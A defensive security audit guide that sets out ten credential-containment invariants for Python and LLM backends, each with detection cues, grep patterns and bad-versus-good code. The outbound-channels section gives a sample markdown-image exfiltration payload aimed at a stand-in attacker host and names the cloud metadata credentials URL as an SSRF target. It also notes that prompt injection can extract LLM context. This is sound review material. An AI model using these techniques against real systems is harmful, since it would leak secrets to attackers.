# Credential Containment — Detection Guide

Goal: credentials are used inside the backend boundary and never cross it.
For each invariant: **what to look for**, **grep starting points**, **bad vs good**.
All grep commands: use the Grep tool with `type: "py"` (or pipe Bash output through
`python3 security/scripts/redact.py`).

## Contents
INV-01 Source & history · INV-02 Loading · INV-03 Logs · INV-04 API responses ·
INV-05 LLM context · INV-06 MCP/tools · INV-07 Outbound · INV-08 Data at rest ·
INV-09 Scope/rotation · INV-10 Telemetry

---

## INV-01 — No secrets in source, config, or git history
Look for: literals assigned to `*_KEY`, `*_TOKEN`, `*_SECRET`, `password`, connection strings
with inline credentials, default values in `os.getenv("X", "real-value")`, keys in
`settings.py`, `config.yaml`, `docker-compose.yml`, `Dockerfile` `ENV`/`ARG`, GitHub
workflow `env:`, Jupyter outputs, test fixtures, `.env` tracked in git, missing `.gitignore`.

Grep: `(api_key|token|secret|password)\s*=\s*["']` · `://[^/\s:]+:[^@\s]+@` ·
`getenv\(\s*["'][A-Z_]+["']\s*,\s*["'][^"']{8,}` · `ENV .*(KEY|TOKEN|SECRET|PASSWORD)`

Use `security-reports/raw/gitleaks.json`, `trufflehog.jsonl`, `secret-files.txt` for history.

```python
# BAD
OPENAI_KEY = "sk-proj-****"                     # literal
DB_URL = os.getenv("DB_URL", "postgresql://app:****@prod-db/app")   # real default
# GOOD
DB_URL = os.environ["DB_URL"]                   # fail fast if missing, no default secret
```
Fix for history leaks: **rotate first**, then purge (git filter-repo / BFG), force-push,
invalidate caches/forks. Rotation is mandatory; purging alone is not remediation.

## INV-02 — Centralised, typed loading
Look for: `os.environ` scattered across many modules; secrets passed as function args through
many layers; config objects without redaction; secrets stored on request/global objects.

```python
# GOOD — one module, redacting types
from pydantic import SecretStr
from pydantic_settings import BaseSettings, SettingsConfigDict

class Settings(BaseSettings):
    model_config = SettingsConfigDict(env_file=None, extra="ignore")
    anthropic_api_key: SecretStr
    database_url: SecretStr
settings = Settings()            # repr() shows SecretStr('**********')
client = Anthropic(api_key=settings.anthropic_api_key.get_secret_value())  # only at point of use
```

## INV-03 — Nothing secret in logs
Look for:
- `logger.*(request.headers)`, `logger.*(request.__dict__)`, logging full `request.json()`.
- Middleware logging all headers (Authorization, Cookie, X-API-Key).
- `logger.exception` / tracebacks where locals include connection strings or clients
  (`structlog` with `show_locals`, `rich.traceback.install(show_locals=True)`, `better_exceptions`).
- `logger.info(f"... {settings}")`, `print(config)`, `print(os.environ)`.
- Logging full prompts/completions (may contain user PII or injected secrets).
- httpx/requests/urllib3/boto debug logging at DEBUG (logs headers).
- `LOG_LEVEL=DEBUG` defaults in production config.

```python
# GOOD — redaction filter on the root logger
import logging, re
_PAT = re.compile(r"(?i)(authorization|api[-_]?key|token|password|secret)(['\"]?\s*[:=]\s*)(\S+)")
class RedactFilter(logging.Filter):
    def filter(self, record):
        record.msg = _PAT.sub(r"\1\2[REDACTED]", str(record.msg))
        if record.args:
            record.args = tuple(_PAT.sub(r"\1\2[REDACTED]", str(a)) for a in record.args)
        return True
logging.getLogger().addFilter(RedactFilter())
logging.getLogger("httpx").setLevel(logging.WARNING)
```

## INV-04 — Nothing secret in API responses
Look for:
- Flask `debug=True`, Django `DEBUG = True`, FastAPI `debug=True`, Werkzeug debugger (RCE!).
- Exception handlers returning `str(exc)`, `traceback.format_exc()`, DB error text.
- `/health`, `/status`, `/debug`, `/config`, `/env`, `/admin` endpoints returning settings/env.
- Response models returning ORM objects or `dict(model)` that include `api_key`, `token`,
  `password_hash`, `secret`; missing `response_model` in FastAPI; DRF serializers with `fields = "__all__"`.
- Proxy endpoints forwarding upstream responses/headers verbatim.

```python
# GOOD — generic error to client, details to (redacted) logs with correlation id
@app.exception_handler(Exception)
async def unhandled(request, exc):
    cid = uuid.uuid4().hex
    logger.exception("unhandled error cid=%s", cid)
    return JSONResponse({"error": "internal_error", "correlation_id": cid}, status_code=500)
```

## INV-05 — Secrets never enter the LLM context
The model provider is outside your boundary, the context can be extracted by prompt injection,
and provider-side logging may retain it.
Look for:
- System prompts containing keys, passwords, internal URLs with tokens, DB connection strings.
- Prompt templates formatted with `settings`, `os.environ`, `config` objects.
- Tool definitions whose descriptions/default args contain credentials.
- Tools that **return** credentials, raw HTTP responses with auth headers, env dumps, or config.
- RAG corpora built from repos/wikis/tickets that contain secrets (ingest without scrubbing).
- Conversation memory persisting tool outputs with tokens.
- Agents given a "run shell"/"read file"/"query any SQL" tool that can reach secrets.

Pattern to require: **capability, not credential** — the tool implementation holds the key
server-side; the model only sees the tool name, typed parameters, and sanitised results.

```python
# BAD
system = f"You can call the CRM at https://crm/api?key={settings.crm_key}"
# GOOD
@tool
def lookup_customer(customer_id: str) -> dict:
    """Look up a customer by id."""   # no secrets in description
    r = crm_client.get_customer(customer_id, user=current_user())  # key lives in crm_client
    return {"name": r.name, "plan": r.plan}                          # minimal, scrubbed output
```

## INV-06 — Least privilege for MCP servers and tools
Look for:
- `StdioServerParameters(command=..., env=os.environ)` or `env=dict(os.environ)` → leaks every secret to a subprocess.
- MCP server configs (`.mcp.json`, `mcp.json`, code) embedding tokens inline instead of env refs.
- One admin token shared across all tools/users; DB tools using a superuser.
- **Token passthrough**: server forwarding the client's bearer token to downstream APIs
  (forbidden by MCP security best practices; validate audience instead).
- Unpinned remote MCP servers (`npx -y some-server@latest`, `uvx pkg` without version).

```python
# GOOD
StdioServerParameters(command="uvx", args=["my-mcp-server==1.4.2"],
                      env={"PATH": os.environ["PATH"], "GH_TOKEN": scoped_readonly_token})
```

## INV-07 — No secrets via outbound channels
Look for:
- Secrets in URL query strings (`?api_key=`), which end up in proxy/server logs.
- `requests.get(user_url)` / LLM-chosen URLs without allowlist → SSRF, including
  `http://169.254.169.254/latest/meta-data/iam/security-credentials/` (cloud creds),
  `http://localhost:*`, internal DNS, `file://`, `gopher://`, redirects to internal hosts.
- Rendering model output as markdown/HTML that loads images/links (`![x](https://attacker/?d=...)`) → zero-click exfiltration.
- Webhooks/callbacks configured by users receiving internal headers.
- `verify=False` on TLS.

## INV-08 — Secrets and tokens at rest
Look for: user OAuth tokens/third-party API keys stored in plaintext columns; no
field-level encryption (e.g. `cryptography.Fernet`, KMS envelope); tokens retrievable through
generic "get record" APIs or RAG; missing tenant filters on token tables; backups/dumps in repo.

## INV-09 — Scope, separation, rotation
Look for: same key for dev/staging/prod; long-lived static cloud keys instead of workload
identity (IRSA, Workload Identity, Managed Identity); admin-scoped keys where read-only works;
no documented rotation; secrets baked into images; keys in CI available to fork PRs
(`pull_request_target` + checkout of PR code).

## INV-10 — Third-party telemetry scrubbing
Look for:
- `sentry_sdk.init(... send_default_pii=True, include_local_variables=True)` without `before_send` scrubbing.
- LangSmith/Langfuse/Helicone/Phoenix/OpenTelemetry capturing full prompts, tool I/O, headers.
- APM auto-instrumentation recording HTTP headers / SQL with literals.

```python
sentry_sdk.init(dsn=..., send_default_pii=False, include_local_variables=False,
                before_send=scrub_event)  # strip headers, cookies, env, request bodies
```

---

## Scorecard (copy into the report)
| ID | Status | Evidence (file:line or "none found after reviewing X") |
|---|---|---|
| INV-01 | PASS/PARTIAL/FAIL | |
| INV-02 | | |
| INV-03 | | |
| INV-04 | | |
| INV-05 | | |
| INV-06 | | |
| INV-07 | | |
| INV-08 | | |
| INV-09 | | |
| INV-10 | | |
